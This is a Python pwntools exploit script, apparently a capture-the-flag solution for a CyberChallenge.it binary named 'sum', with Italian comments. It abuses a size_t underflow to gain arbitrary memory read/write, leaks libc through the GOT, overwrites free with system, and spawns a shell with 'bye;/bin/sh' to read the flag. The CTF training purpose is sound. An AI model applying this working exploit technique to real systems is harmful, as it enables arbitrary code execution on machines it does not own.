#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template sum
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or 'sum')

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR

# Use the specified remote libc version unless explicitly told to use the
# local system version with the `LOCAL_LIBC` argument.
# ./exploit.py LOCAL LOCAL_LIBC
# Dato che uso una libc "custom" devo specificarlo quando faccio l'attacco:
if args.REMOTE: # Se sto facendo la challenge remota uso quella che mi è stata fornita
    libc = ELF('./libc-2.27.so') 
else:   # Sennò uso la mia
    libc = exe.libc

def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    elif args.REMOTE:
        host = "sum.challs.cyberchallenge.it"
        port = 9134
        return remote(host,port, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak main
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     amd64-64-little
# RELRO:      Partial RELRO
# Stack:      Canary found
# NX:         NX enabled
# PIE:        No PIE (0x400000)
# FORTIFY:    Enabled
# Stripped:   No

putsGOT = exe.got['puts']
freeGOT = exe.got['free']

io = start()

'''
Il programma non fa controlli sulla grandezza del pool di memoria che alloco con calloc, la variabile che si salva quanti numeri voglio inserire è di tipo size_t che in un sistema a 64 bit è un intero senza segno a 64 bit (unsignet)
Allora inserendo "-1" questo viene interpretato come unsigned, in binario "-" diventa il numero massimo possibile per 64 bit ovvero 0xffffffffffffffff (circa 18T), quindi mi permette di superare il controllo se vado a leggere o scrivere out of bound, permettendomi di scrivere e leggere su porzioni arbitrarie di memoria.

A questo punto facendo la calloc(~18T, 8) la calloc fallisce in quanto non ha abbastanza spazio per allocare 18Trilioni di blocchi da 8 byte, ritornando un puntatore a void 0x0.
Ma a questo punto accedendo all'array con get o set (offerti dalla logica del programma) viene sfruttata la logica dei puntatori per accedere all'indirizzo di memoria desiderata, per esempio accedendo a array[3] verrà calcolato 0x0+3*8 come indirizzo di memoria da cercare, quindi capiamo che posso leggere e/o scrivere da e su qualsiasi indirizzo di memoria
'''
print(io.recvuntil(b"> ").decode())
io.sendline(b"-1")

# Inizio con il leakkarmi la puts in modo da poter calcolare la base della libc
print(io.recvuntil(b"bye\n\n> ").decode())
payload = f"get {putsGOT//8}"
io.sendline(payload.encode())
puts_add_raw = io.recvline().decode().strip()
puts_add_int = int(puts_add_raw)   # Mi viene stampato come %ld un long decimal è in base 10
print(f"Indirizzo vero della puts: {hex(puts_add_int)}")

# Aggiorno la base della libc semplicemente sottraendo l'offset all'indirizzo leakkato
libc.address = puts_add_int - libc.symbols['puts']
print(f"Base della libc: {hex(libc.address)}")

# A questo punto posso trovare automaticamente l'indirizzo della system
system_add = libc.symbols['system']
print(f"System: {hex(system_add)}")


print(io.recvuntil(b"bye\n\n> ").decode())
# E posso sostituire il contenuto della GOT della free con una chiamata a system, in modo che quando uscirò dal programma e farò free(input) (ad esempio a seguito di bye) allora il mio input verrà interpretato come un comando
payload = f"set {freeGOT//8} {int(system_add)}"
io.sendline(payload.encode())

# A questo punto per far fallire il programma eseguendo il mio comando mi basta fare "bye;/bin/sh" perchè leggendo "bye" passo il controllo e il mio input finisce nella free (che ora è system) che eseguirà "bye" fallendo ma poi eseguirà "/bin/sh" restituendomi una shell
print(io.recvuntil(b"bye\n\n> ").decode())
payload = "bye;/bin/sh"
io.sendline(payload.encode())

print(io.recvuntil(b"sh: 1: bye: not found").decode())
payload = "cat flag.txt"
io.sendline(payload.encode())

io.recvline()
flag = io.recvline().strip().decode()
print(flag)




io.close()

